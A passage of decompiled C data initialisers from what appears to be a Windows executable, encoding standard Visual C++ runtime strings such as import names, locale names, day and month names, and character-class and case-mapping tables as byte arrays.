  0, 103, 0, 114, 0, 97, 0, 109, 0, 58, 0, 32},
  {60, 0, 112, 0, 114, 0, 111, 0, 103, 0, 114, 0, 97, 0, 109, 0, 32, 0, 110, 0, 97, 0, 109, 0, 101, 0, 32, 0, 117, 0, 110, 0, 107, 0, 110, 0, 
  111, 0, 119, 0, 110, 0, 62},
  {46, 0, 46, 0, 46},
  {10, 0, 10, 0, 0, 0, 0, 0, 0, 0, 0, 0, 77, 0, 105, 0, 99, 0, 114, 0, 111, 0, 115, 0, 111, 0, 102, 0, 116, 0, 32, 0, 86, 0, 105, 0, 115, 0, 
  117, 0, 97, 0, 108, 0, 32, 0, 67, 0, 43, 0, 43, 0, 32, 0, 82, 0, 117, 0, 110, 0, 116, 0, 105, 0, 109, 0, 101, 0, 32, 0, 76, 0, 105, 0, 98, 0, 
  114, 0, 97, 0, 114, 0, 121},
  {107, 0, 101, 0, 114, 0, 110, 0, 101, 0, 108, 0, 51, 0, 50, 0, 46, 0, 100, 0, 108, 0, 108, 0, 0, 0, 0, 0, 70, 108, 115, 65, 108, 108, 111, 99, 
  0, 0, 0, 0, 70, 108, 115, 70, 114, 101, 101, 0, 70, 108, 115, 71, 101, 116, 86, 97, 108, 117, 101, 0, 70, 108, 115, 83, 101, 116, 86, 97, 
  108, 117, 101, 0, 73, 110, 105, 116, 105, 97, 108, 105, 122, 101, 67, 114, 105, 116, 105, 99, 97, 108, 83, 101, 99, 116, 105, 111, 110, 69, 
  120, 0, 67, 114, 101, 97, 116, 101, 69, 118, 101, 110, 116, 69, 120, 87, 0, 0, 67, 114, 101, 97, 116, 101, 83, 101, 109, 97, 112, 104, 111, 
  114, 101, 69, 120, 87, 0, 0, 83, 101, 116, 84, 104, 114, 101, 97, 100, 83, 116, 97, 99, 107, 71, 117, 97, 114, 97, 110, 116, 101, 101, 0, 67, 
  114, 101, 97, 116, 101, 84, 104, 114, 101, 97, 100, 112, 111, 111, 108, 84, 105, 109, 101, 114, 0, 0, 0, 83, 101, 116, 84, 104, 114, 101, 97, 
  100, 112, 111, 111, 108, 84, 105, 109, 101, 114, 0, 0, 87, 97, 105, 116, 70, 111, 114, 84, 104, 114, 101, 97, 100, 112, 111, 111, 108, 84, 
  105, 109, 101, 114, 67, 97, 108, 108, 98, 97, 99, 107, 115, 0, 67, 108, 111, 115, 101, 84, 104, 114, 101, 97, 100, 112, 111, 111, 108, 84, 
  105, 109, 101, 114, 0, 0, 0, 0, 67, 114, 101, 97, 116, 101, 84, 104, 114, 101, 97, 100, 112, 111, 111, 108, 87, 97, 105, 116, 0, 0, 0, 0, 83, 
  101, 116, 84, 104, 114, 101, 97, 100, 112, 111, 111, 108, 87, 97, 105, 116, 0, 0, 0, 67, 108, 111, 115, 101, 84, 104, 114, 101, 97, 100, 112, 
  111, 111, 108, 87, 97, 105, 116, 0, 70, 108, 117, 115, 104, 80, 114, 111, 99, 101, 115, 115, 87, 114, 105, 116, 101, 66, 117, 102, 102, 101, 
  114, 115, 0, 0, 0, 0, 70, 114, 101, 101, 76, 105, 98, 114, 97, 114, 121, 87, 104, 101, 110, 67, 97, 108, 108, 98, 97, 99, 107, 82, 101, 116, 
  117, 114, 110, 115, 0, 0, 71, 101, 116, 67, 117, 114, 114, 101, 110, 116, 80, 114, 111, 99, 101, 115, 115, 111, 114, 78, 117, 109, 98, 101, 
  114, 0, 0, 0, 71, 101, 116, 76, 111, 103, 105, 99, 97, 108, 80, 114, 111, 99, 101, 115, 115, 111, 114, 73, 110, 102, 111, 114, 109, 97, 116, 
  105, 111, 110, 0, 0, 67, 114, 101, 97, 116, 101, 83, 121, 109, 98, 111, 108, 105, 99, 76, 105, 110, 107, 87, 0, 83, 101, 116, 68, 101, 102, 
  97, 117, 108, 116, 68, 108, 108, 68, 105, 114, 101, 99, 116, 111, 114, 105, 101, 115, 0, 0, 0, 0, 69, 110, 117, 109, 83, 121, 115, 116, 101, 
  109, 76, 111, 99, 97, 108, 101, 115, 69, 120, 0, 67, 111, 109, 112, 97, 114, 101, 83, 116, 114, 105, 110, 103, 69, 120, 0, 71, 101, 116, 68, 
  97, 116, 101, 70, 111, 114, 109, 97, 116, 69, 120, 0, 71, 101, 116, 76, 111, 99, 97, 108, 101, 73, 110, 102, 111, 69, 120, 0, 71, 101, 116, 
  84, 105, 109, 101, 70, 111, 114, 109, 97, 116, 69, 120, 0, 71, 101, 116, 85, 115, 101, 114, 68, 101, 102, 97, 117, 108, 116, 76, 111, 99, 97, 
  108, 101, 78, 97, 109, 101, 0, 0, 0, 0, 73, 115, 86, 97, 108, 105, 100, 76, 111, 99, 97, 108, 101, 78, 97, 109, 101, 0, 0, 0, 76, 67, 77, 97, 
  112, 83, 116, 114, 105, 110, 103, 69, 120, 0, 0, 0, 71, 101, 116, 67, 117, 114, 114, 101, 110, 116, 80, 97, 99, 107, 97, 103, 101, 73, 100, 
  0, 71, 101, 116, 84, 105, 99, 107, 67, 111, 117, 110, 116, 54, 52, 0, 0, 71, 101, 116, 70, 105, 108, 101, 73, 110, 102, 111, 114, 109, 97, 
  116, 105, 111, 110, 66, 121, 72, 97, 110, 100, 108, 101, 69, 120, 87, 0, 0, 0, 83, 101, 116, 70, 105, 108, 101, 73, 110, 102, 111, 114, 109, 
  97, 116, 105, 111, 110, 66, 121, 72, 97, 110, 100, 108, 101, 87, 0, 0, 0, 0, 0, 6, 128, 128, 134, 128, 129, 128, 0, 0, 16, 3, 134, 128, 134, 
  130, 128, 20, 5, 5, 69, 69, 69, 133, 133, 133, 5, 0, 0, 48, 48, 128, 80, 128, 136, 0, 8, 0, 40, 39, 56, 80, 87, 128, 0, 7, 0, 55, 48, 48, 80, 
  80, 136, 0, 0, 0, 32, 40, 128, 136, 128, 128, 0, 0, 0, 96, 104, 96, 104, 104, 104, 8, 8, 7, 120, 112, 112, 119, 112, 112, 8, 8, 0, 0, 8, 0, 
  8, 0, 7, 8},
  {(void *)&byte_40e054, (void *)&byte_40e060, (void *)&byte_40e06c, (void *)&byte_40e078},
  {106, 0, 97, 0, 45, 0, 74, 0, 80},
  {122, 0, 104, 0, 45, 0, 67, 0, 78},
  {107, 0, 111, 0, 45, 0, 75, 0, 82},
  {122, 0, 104, 0, 45, 0, 84, 0, 87, 0, 0, 0, 83, 117, 110, 0, 77, 111, 110, 0, 84, 117, 101},
};
__declspec(align(16)) struct data_40e1b0 data_40e1b0 = {
  {83, 0, 117, 0, 110},
  {77, 0, 111, 0, 110},
  {84, 0, 117, 0, 101},
  {87, 0, 101, 0, 100},
  {84, 0, 104, 0, 117},
  {70, 0, 114, 0, 105},
  {83, 0, 97, 0, 116},
  {83, 0, 117, 0, 110, 0, 100, 0, 97, 0, 121},
  {77, 0, 111, 0, 110, 0, 100, 0, 97, 0, 121},
  {84, 0, 117, 0, 101, 0, 115, 0, 100, 0, 97, 0, 121},
  {87, 0, 101, 0, 100, 0, 110, 0, 101, 0, 115, 0, 100, 0, 97, 0, 121},
  {84, 0, 104, 0, 117, 0, 114, 0, 115, 0, 100, 0, 97, 0, 121},
  {70, 0, 114, 0, 105, 0, 100, 0, 97, 0, 121},
  {83, 0, 97, 0, 116, 0, 117, 0, 114, 0, 100, 0, 97, 0, 121},
  {74, 0, 97, 0, 110},
  {70, 0, 101, 0, 98},
  {77, 0, 97, 0, 114},
  {65, 0, 112, 0, 114},
  {77, 0, 97, 0, 121},
  {74, 0, 117, 0, 110},
  {74, 0, 117, 0, 108},
  {65, 0, 117, 0, 103},
  {83, 0, 101, 0, 112},
  {79, 0, 99, 0, 116},
  {78, 0, 111, 0, 118},
  {68, 0, 101, 0, 99},
  {74, 0, 97, 0, 110, 0, 117, 0, 97, 0, 114, 0, 121},
  {70, 0, 101, 0, 98, 0, 114, 0, 117, 0, 97, 0, 114, 0, 121},
  {77, 0, 97, 0, 114, 0, 99, 0, 104},
  {65, 0, 112, 0, 114, 0, 105, 0, 108},
  {74, 0, 117, 0, 110, 0, 101},
  {74, 0, 117, 0, 108, 0, 121},
  {65, 0, 117, 0, 103, 0, 117, 0, 115, 0, 116},
  {83, 0, 101, 0, 112, 0, 116, 0, 101, 0, 109, 0, 98, 0, 101, 0, 114},
  {79, 0, 99, 0, 116, 0, 111, 0, 98, 0, 101, 0, 114},
  {78, 0, 111, 0, 118, 0, 101, 0, 109, 0, 98, 0, 101, 0, 114},
  {68, 0, 101, 0, 99, 0, 101, 0, 109, 0, 98, 0, 101, 0, 114},
  {65, 0, 77},
  {80, 0, 77},
  {77, 0, 77, 0, 47, 0, 100, 0, 100, 0, 47, 0, 121, 0, 121},
  {100, 0, 100, 0, 100, 0, 100, 0, 44, 0, 32, 0, 77, 0, 77, 0, 77, 0, 77, 0, 32, 0, 100, 0, 100, 0, 44, 0, 32, 0, 121, 0, 121, 0, 121, 0, 121},
  {72, 0, 72, 0, 58, 0, 109, 0, 109, 0, 58, 0, 115, 0, 115},
  {101, 0, 110, 0, 45, 0, 85, 0, 83, 0, 0, 0, 85, 0, 83, 0, 69, 0, 82, 0, 51, 0, 50, 0, 46, 0, 68, 0, 76, 0, 76, 0, 0, 0, 0, 0, 77, 101, 115, 
  115, 97, 103, 101, 66, 111, 120, 87, 0, 71, 101, 116, 65, 99, 116, 105, 118, 101, 87, 105, 110, 100, 111, 119, 0, 71, 101, 116, 76, 97, 115, 
  116, 65, 99, 116, 105, 118, 101, 80, 111, 112, 117, 112, 0, 0, 71, 101, 116, 85, 115, 101, 114, 79, 98, 106, 101, 99, 116, 73, 110, 102, 111, 
  114, 109, 97, 116, 105, 111, 110, 87, 0, 0, 0, 71, 101, 116, 80, 114, 111, 99, 101, 115, 115, 87, 105, 110, 100, 111, 119, 83, 116, 97, 116, 
  105, 111, 110},
  {32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 40, 0, 40, 0, 40, 0, 40, 0, 40, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 
  32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 72, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 
  16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 132, 0, 132, 0, 132, 0, 132, 0, 132, 0, 132, 0, 132, 0, 132, 0, 132, 0, 132, 0, 16, 
  0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 129, 0, 129, 0, 129, 0, 129, 0, 129, 0, 129, 0, 1, 0, 1, 0, 1, 0, 1, 0, 1, 0, 1, 0, 1, 0, 1, 0, 
  1, 0, 1, 0, 1, 0, 1, 0, 1, 0, 1, 0, 1, 0, 1, 0, 1, 0, 1, 0, 1, 0, 1, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 130, 0, 130, 0, 130, 0, 
  130, 0, 130, 0, 130, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 0, 2, 
  0, 16, 0, 16, 0, 16, 0, 16, 0, 32},
  {32},
  {32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 40, 0, 40, 0, 40, 0, 40, 0, 40, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 
  32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 72, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 
  16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 132, 0, 132, 0, 132, 0, 132, 0, 132, 0, 132, 0, 132, 0, 132, 0, 132, 0, 132, 0, 16, 0, 16, 
  0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 129, 1, 129, 1, 129, 1, 129, 1, 129, 1, 129, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 
  1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 130, 1, 130, 1, 130, 1, 130, 1, 
  130, 1, 130, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 16, 
  0, 16, 0, 16, 0, 16, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 
  0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 32, 0, 8, 0, 16, 0, 16, 0, 16, 0, 
  16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 
  16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 16, 0, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 
  1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 16, 0, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 
  1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 16, 0, 2, 1, 2, 1, 2, 1, 2, 1, 2, 1, 
  2, 1, 2, 1, 2, 1, 1, 1, 0, 0, 0, 0, 128, 129, 130, 131, 132, 133, 134, 135, 136, 137, 138, 139, 140, 141, 142, 143, 144, 145, 146, 147, 148, 
  149, 150, 151, 152, 153, 154, 155, 156, 157, 158, 159, 160, 161, 162, 163, 164, 165, 166, 167, 168, 169, 170, 171, 172, 173, 174, 175, 176, 
  177, 178, 179, 180, 181, 182, 183, 184, 185, 186, 187, 188, 189, 190, 191, 192, 193, 194, 195, 196, 197, 198, 199, 200, 201, 202, 203, 204, 
  205, 206, 207, 208, 209, 210, 211, 212, 213, 214, 215, 216, 217, 218, 219, 220, 221, 222, 223, 224, 225, 226, 227, 228, 229, 230, 231, 232, 
  233, 234, 235, 236, 237, 238, 239, 240, 241, 242, 243, 244, 245, 246, 247, 248, 249, 250, 251, 252, 253, 254, 255, 0, 1, 2, 3, 4, 5, 6, 7, 8, 
  9, 10, 11, 12, 13, 14, 15, 16, 17, 18, 19, 20, 21, 22, 23, 24, 25, 26, 27, 28, 29, 30, 31, 32, 33, 34, 35, 36, 37, 38, 39, 40, 41, 42, 43, 
  44, 45, 46, 47, 48, 49, 50, 51, 52, 53, 54, 55, 56, 57, 58, 59, 60, 61, 62, 63, 64, 97, 98, 99, 100, 101, 102, 103, 104, 105, 106, 107, 108, 
  109, 110, 111, 112, 113, 114, 115, 116, 117, 118, 119, 120, 121, 122, 91, 92, 93, 94, 95, 96, 97, 98, 99, 100, 101, 102, 103, 104, 105, 106, 
  107, 108, 109, 110, 111, 112, 113, 114, 115, 116, 117, 118, 119, 120, 121, 122, 123, 124, 125, 126, 127, 128, 129, 130, 131, 132, 133, 134, 
  135, 136, 137, 138, 139, 140, 141, 142, 143, 144, 145, 146, 147, 148, 149, 150, 151, 152, 153, 154, 155, 156, 157, 158, 159, 160, 161, 162, 
  163, 164, 165, 166, 167, 168, 169, 170, 171, 172, 173, 174, 175, 176, 177, 178, 179, 180, 181, 182, 183, 184, 185, 186, 187, 188, 189, 190, 
  191, 192, 193, 194, 195, 196, 197, 198, 199, 200, 201, 202, 203, 204, 205, 206, 207, 208, 209, 210, 211, 212, 213, 214, 215, 216, 217, 218, 
  219, 220, 221, 222, 223, 224, 225, 226, 227, 228, 229, 230, 231, 232, 233, 234, 235, 236, 237, 238, 239, 240, 241, 242, 243, 244, 245, 246, 
  247, 248, 249, 250, 251, 252, 253, 254, 255, 128, 129, 130, 131, 132, 133, 134, 135, 136, 137, 138, 139, 140, 141, 142, 143, 144, 145, 146, 
  147, 148, 149, 150, 151, 152, 153, 154, 155, 156, 157, 158, 159, 160, 161, 162, 163, 164, 165, 166, 167, 168, 169, 170, 171, 172, 173, 174, 
  175, 176, 177, 178, 179, 180, 181, 182, 183, 184, 185, 186, 187, 188, 189, 190, 191, 192, 193, 194, 195, 196, 197, 198, 199, 200, 201, 202, 
  203, 204, 205, 206, 207, 208, 209, 210, 211, 212, 213, 214, 215, 216, 217, 218, 219, 220, 221, 222, 223, 224, 225, 226, 227, 228, 229, 230, 
  231, 232, 233, 234, 235, 236, 237, 238, 239, 240, 241, 242, 243, 244, 245, 246, 247, 248, 249, 250, 251, 252, 253, 254, 255, 0, 1, 2, 3, 4, 
  5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 17, 18, 19, 20, 21, 22, 23, 24, 25, 26, 27, 28, 29, 30, 31, 32, 33, 34, 35, 36, 37, 38, 39, 40, 
  41, 42, 43, 44, 45, 46, 47, 48, 49, 50, 51, 52, 53, 54, 55, 56, 57, 58, 59, 60, 61, 62, 63, 64, 65, 66, 67, 68, 69, 70, 71, 72, 73, 74, 75, 
  76, 77, 78, 79, 80, 81, 82, 83, 84, 85, 86, 87, 88, 89, 90, 91, 92, 93, 94, 95, 96, 65, 66, 67, 68, 69, 70, 71, 72, 73, 74, 75, 76, 77, 78, 
  79, 80, 81, 82, 83, 84, 85, 86, 87, 88, 89, 90, 123, 124, 125, 126, 127, 128, 129, 130, 131, 132, 133, 134, 135, 136, 137, 138, 139, 140, 
  141, 142, 143, 144, 145, 146, 147, 148, 149, 150, 151, 152, 153, 154, 155, 156, 157, 158, 159, 160, 161, 162, 163, 164, 165, 166, 167, 168, 
  169, 170, 171, 172, 173, 174, 175, 176, 177, 178, 179, 180, 181, 182, 183, 184, 185, 186, 187, 188, 189, 190, 191, 192, 193, 194, 195, 196, 
  197, 198, 199, 200, 201, 202, 203, 204, 205, 206, 207, 208, 209, 210, 211, 212, 213, 214, 215, 216, 217, 218, 219, 220, 221, 222, 223, 224, 
  225, 226, 227, 228, 229, 230, 231, 232, 233, 234, 235, 236, 237, 238, 239, 240, 241, 242, 243, 244, 245, 246, 247, 248, 249, 250, 251, 252, 
  253, 254, 255},
  {1, (int)(void *)&byte_40faa8, 2, (int)(void *)&byte_40fab0, 3, (int)(void *)&byte_40fab8, 4, (int)(void *)&byte_40fac0, 5, 
  (int)(void *)&byte_40fad0, 6, (int)(void *)&byte_40fad8, 7, (int)(void *)&byte_40fae0, 8, (int)(void *)&byte_40fae8, 9, (int)(void *)&byte_40faf0, 
  10, (int)(void *)&byte_40faf8, 11, (int)(void *)&byte_40fb00, 12, (int)(void *)&byte_40fb08, 13, (int)(void *)&byte_40fb10, 14, 
  (int)(void *)&byte_40fb18, 15, (int)(void *)&byte_40fb20, 16, (int)(void *)&byte_40fb28, 17, (int)(void *)&byte_40fb30, 18, 
  (int)(void *)&byte_40fb38, 19, (int)(void *)&byte_40fb40, 20, (int)(void *)&byte_40fb48, 21, (int)(void *)&byte_40fb50, 22, 
  (int)(void *)&byte_40fb58, 24, (int)(void *)&byte_40fb60, 25, (int)(void *)&byte_40fb68, 26, (int)(void *)&byte_40fb70, 27, 
  (int)(void *)&byte_40fb78, 28, (int)(void *)&byte_40fb80, 29, (int)(void *)&byte_40fb88, 30, (int)(void *)&byte_40fb90, 31, 
  (int)(void *)&byte_40fb98, 32, (int)(void *)&byte_40fba0, 33, (int)(void *)&byte_40fba8, 34, (int)(void *)&byte_40fbb0, 35, 
  (int)(void *)&byte_40fbb8, 36, (int)(void *)&byte_40fbc0, 37, (int)(void *)&byte_40fbc8, 38, (int)(void *)&byte_40fbd0, 39, 
  (int)(void *)&byte_40fbd8, 41, (int)(void *)&byte_40fbe0, 42, (int)(void *)&byte_40fbe8, 43, (int)(void *)&byte_40fbf0, 44, 
  (int)(void *)&byte_40fbf8, 45, (int)(void *)&byte_40fc00, 47, (int)(void *)&byte_40fc08, 54, (int)(void *)&byte_40fc10, 55, 
  (int)(void *)&byte_40fc18, 56, (int)(void *)&byte_40fc20, 57, (int)(void *)&byte_40fc28, 62, (int)(void *)&byte_40fc30, 63, 
  (int)(void *)&byte_40fc38, 64, (int)(void *)&byte_40fc40, 65, (int)(void *)&byte_40fc48, 67, (int)(void *)&byte_40fc50, 68, 
  (int)(void *)&byte_40fc58, 70, (int)(void *)&byte_40fc60, 71, (int)(void *)&byte_40fc68, 73, (int)(void *)&byte_40fc70, 74, 
  (int)(void *)&byte_40fc78, 75, (int)(void *)&byte_40fc80, 78, (int)(void *)&byte_40fc88, 79, (int)(void *)&byte_40fc90, 80, 
  (int)(void *)&byte_40fc98, 86, (int)(void *)&byte_40fca0, 87, (int)(void *)&byte_40fca8, 90, (int)(void *)&byte_40fcb0, 101, 
  (int)(void *)&byte_40fcb8, 127, (int)(void *)&byte_40fcc0, 1025, (int)(void *)&byte_40fcc4, 1026, (int)(void *)&byte_40fcd0, 1027, 
  (int)(void *)&byte_40fcdc, 1028, (int)(void *)&byte_40e078, 1029, (int)(void *)&byte_40fce8, 1030, (int)(void *)&byte_40fcf4, 1031, 
  (int)(void *)&byte_40fd00, 1032, (int)(void *)&byte_40fd0c, 1033, (int)(void *)&byte_40e3d4, 1035, (int)(void *)&byte_40fd18, 1036, 
  (int)(void *)&byte_40fd24, 1037, (int)(void *)&byte_40fd30, 1038, (int)(void *)&byte_40fd3c, 1039, (int)(void *)&byte_40fd48, 1040, 
  (int)(void *)&byte_40fd54, 1041, (int)(void *)&byte_40e054, 1042, (int)(void *)&byte_40e06c, 1043, (int)(void *)&byte_40fd60, 1044, 
  (int)(void *)&byte_40fd6c, 1045, (int)(void *)&byte_40fd78, 1046, (int)(void *)&byte_40fd84, 1048, (int)(void *)&byte_40fd90, 1049, 
  (int)(void *)&byte_40fd9c, 1050, (int)(void *)&byte_40fda8, 1051, (int)(void *)&byte_40fdb4, 1052, (int)(void *)&byte_40fdc0, 1053, 
  (int)(void *)&byte_40fdcc, 1054, (int)(void *)&byte_40fdd8, 1055, (int)(void *)&byte_40fde4, 1056, (int)(void *)&byte_40fdf0, 1057, 
  (int)(void *)&byte_40fdfc, 1058, (int)(void *)&byte_40fe08, 1059, (int)(void *)&byte_40fe14, 1060, (int)(void *)&byte_40fe20, 1061, 
  (int)(void *)&byte_40fe2c, 1062, (int)(void *)&byte_40fe38, 1063, (int)(void *)&byte_40fe44, 1065, (int)(void *)&byte_40fe50, 1066, 
  (int)(void *)&byte_40fe5c, 1067, (int)(void *)&byte_40fe68, 1068, (int)(void *)&byte_40fe74, 1069, (int)(void *)&byte_40fe8c, 1071, 
  (int)(void *)&byte_40fe98, 1074, (int)(void *)&byte_40fea4, 1076, (int)(void *)&byte_40feb0, 1077, (int)(void *)&byte_40febc, 1078, 
  (int)(void *)&byte_40fec8, 1079, (int)(void *)&byte_40fed4, 1080, (int)(void *)&byte_40fee0, 1081, (int)(void *)&byte_40feec, 1082, 
  (int)(void *)&byte_40fef8, 1083, (int)(void *)&byte_40ff04, 1086, (int)(void *)&byte_40ff10, 1087, (int)(void *)&byte_40ff1c, 1088, 
  (int)(void *)&byte_40ff28, 1089, (int)(void *)&byte_40ff34, 1091, (int)(void *)&byte_40ff40, 1092, (int)(void *)&byte_40ff58, 1093, 
  (int)(void *)&byte_40ff64, 1094, (int)(void *)&byte_40ff70, 1095, (int)(void *)&byte_40ff7c, 1097, (int)(void *)&byte_40ff88, 1098, 
  (int)(void *)&byte_40ff94, 1099, (int)(void *)&byte_40ffa0, 1100, (int)(void *)&byte_40ffac, 1102, (int)(void *)&byte_40ffb8, 1103, 
  (int)(void *)&byte_40ffc4, 1104, (int)(void *)&byte_40ffd0, 1106, (int)(void *)&byte_40ffdc, 1110, (int)(void *)&byte_40ffe8, 1111, 
  (int)(void *)&byte_40fff4, 1114, (int)(void *)&byte_410004, 1125, (int)(void *)&byte_410014, 1131, (int)(void *)&byte_410024, 1132, 
  (int)(void *)&byte_410034, 1153, (int)(void *)&byte_410040, 2049, (int)(void *)&byte_41004c, 2052, (int)(void *)&byte_40e060, 2055, 
  (int)(void *)&byte_410058, 2057, (int)(void *)&byte_410064, 2058, (int)(void *)&byte_410070, 2060, (int)(void *)&byte_41007c, 2064, 
  (int)(void *)&byte_410088, 2067, (int)(void *)&byte_410094, 2068, (int)(void *)&byte_4100a0, 2070, (int)(void *)&byte_4100ac, 2074, 
  (int)(void *)&byte_4100b8, 2077, (int)(void *)&byte_4100d0, 2092, (int)(void *)&byte_4100dc, 2107, (int)(void *)&byte_4100f4, 2110, 
  (int)(void *)&byte_410100, 2115, (int)(void *)&byte_41010c, 2155, (int)(void *)&byte_410124, 3073, (int)(void *)&byte_410134, 3076, 
  (int)(void *)&byte_410140, 3079, (int)(void *)&byte_41014c, 3081, (int)(void *)&byte_410158, 3082, (int)(void *)&byte_410164, 3084, 
  (int)(void *)&byte_410170, 3098, (int)(void *)&byte_41017c, 3131, (int)(void *)&byte_410194, 3179, (int)(void *)&byte_4101a0, 4097, 
  (int)(void *)&byte_4101b0, 4100, (int)(void *)&byte_4101bc, 4103, (int)(void *)&byte_4101c8, 4105, (int)(void *)&byte_4101d4, 4106, 
  (int)(void *)&byte_4101e0, 4108, (int)(void *)&byte_4101ec, 4122, (int)(void *)&byte_4101f8, 4155, (int)(void *)&byte_410204, 5121, 
  (int)(void *)&byte_410214, 5124, (int)(void *)&byte_410220, 5127, (int)(void *)&byte_41022c, 5129, (int)(void *)&byte_410238, 5130, 
  (int)(void *)&byte_410244, 5132, (int)(void *)&byte_410250, 5146, (int)(void *)&byte_41025c, 5179, (int)(void *)&byte_410274, 6145, 
  (int)(void *)&byte_410284, 6153, (int)(void *)&byte_410290, 6154, (int)(void *)&byte_41029c, 6156, (int)(void *)&byte_4102a8, 6170, 
  (int)(void *)&byte_4102b4, 6203, (int)(void *)&byte_4102cc, 7169, (int)(void *)&byte_4102dc, 7177, (int)(void *)&byte_4102e8, 7178, 
  (int)(void *)&byte_4102f4, 7194, (int)(void *)&byte_410300, 7227, (int)(void *)&byte_410318, 8193, (int)(void *)&byte_410328, 8201, 
  (int)(void *)&byte_410334, 8202, (int)(void *)&byte_410340, 8251, (int)(void *)&byte_41034c, 9217, (int)(void *)&byte_41035c, 9225, 
  (int)(void *)&byte_410368, 9226, (int)(void *)&byte_410374, 9275, (int)(void *)&byte_410380, 10241, (int)(void *)&byte_410390, 10249, 
  (int)(void *)&byte_41039c, 10250, (int)(void *)&byte_4103a8, 11265, (int)(void *)&byte_4103b4, 11273, (int)(void *)&byte_4103c0, 11274, 
  (int)(void *)&byte_4103cc, 12289, (int)(void *)&byte_4103d8, 12297, (int)(void *)&byte_4103e4, 12298, (int)(void *)&byte_4103f0, 13313, 
  (int)(void *)&byte_4103fc, 13321, (int)(void *)&byte_410408, 13322, (int)(void *)&byte_410414, 14337, (int)(void *)&byte_410420, 14346, 
  (int)(void *)&byte_41042c, 15361, (int)(void *)&byte_410438, 15370, (int)(void *)&byte_410444, 16385, (int)(void *)&byte_410450, 16394, 
  (int)(void *)&byte_41045c, 17418, (int)(void *)&byte_410468, 18442, (int)(void *)&byte_410474, 19466, (int)(void *)&byte_410480, 20490, 
  (int)(void *)&byte_41048c, 31748, (int)(void *)&byte_410498, 31770, (int)(void *)&byte_4104a8},
  {(void *)&byte_40fcc0},
  {66, (int)(void *)&byte_40fc10, 44, (int)(void *)&byte_4104b0, 113, (int)(void *)&byte_40faa8, 0, (int)(void *)&byte_4104bc, 216, 
  (int)(void *)&byte_4104c8, 218, (int)(void *)&byte_4104d4, 177, (int)(void *)&byte_4104e0, 160, (int)(void *)&byte_4104ec, 143, 
  (int)(void *)&byte_4104f8, 207, (int)(void *)&byte_410504, 213, (int)(void *)&byte_410510, 210, (int)(void *)&byte_41051c, 169, 
  (int)(void *)&byte_410528, 185, (int)(void *)&byte_410534, 196, (int)(void *)&byte_410540, 220, (int)(void *)&byte_41054c, 67, 
  (int)(void *)&byte_410558, 204, (int)(void *)&byte_410564, 191, (int)(void *)&byte_410570, 200, (int)(void *)&byte_40fbf8, 41, 
  (int)(void *)&byte_41057c, 155, (int)(void *)&byte_410594, 107, (int)(void *)&byte_40fbb8, 33, (int)(void *)&byte_4105ac, 99, 
  (int)(void *)&byte_40fab0, 1, (int)(void *)&byte_4105b8, 68, (int)(void *)&byte_4105c4, 125, (int)(void *)&byte_4105d0, 183, 
  (int)(void *)&byte_40fab8, 2, (int)(void *)&byte_4105e8, 69, (int)(void *)&byte_40fad0, 4, (int)(void *)&byte_4105f4, 71, 
  (int)(void *)&byte_410600, 135, (int)(void *)&byte_40fad8, 5, (int)(void *)&byte_41060c, 72, (int)(void *)&byte_40fae0, 6, 
  (int)(void *)&byte_410618, 162, (int)(void *)&byte_410624, 145, (int)(void *)&byte_410630, 73, (int)(void *)&byte_41063c, 179, 
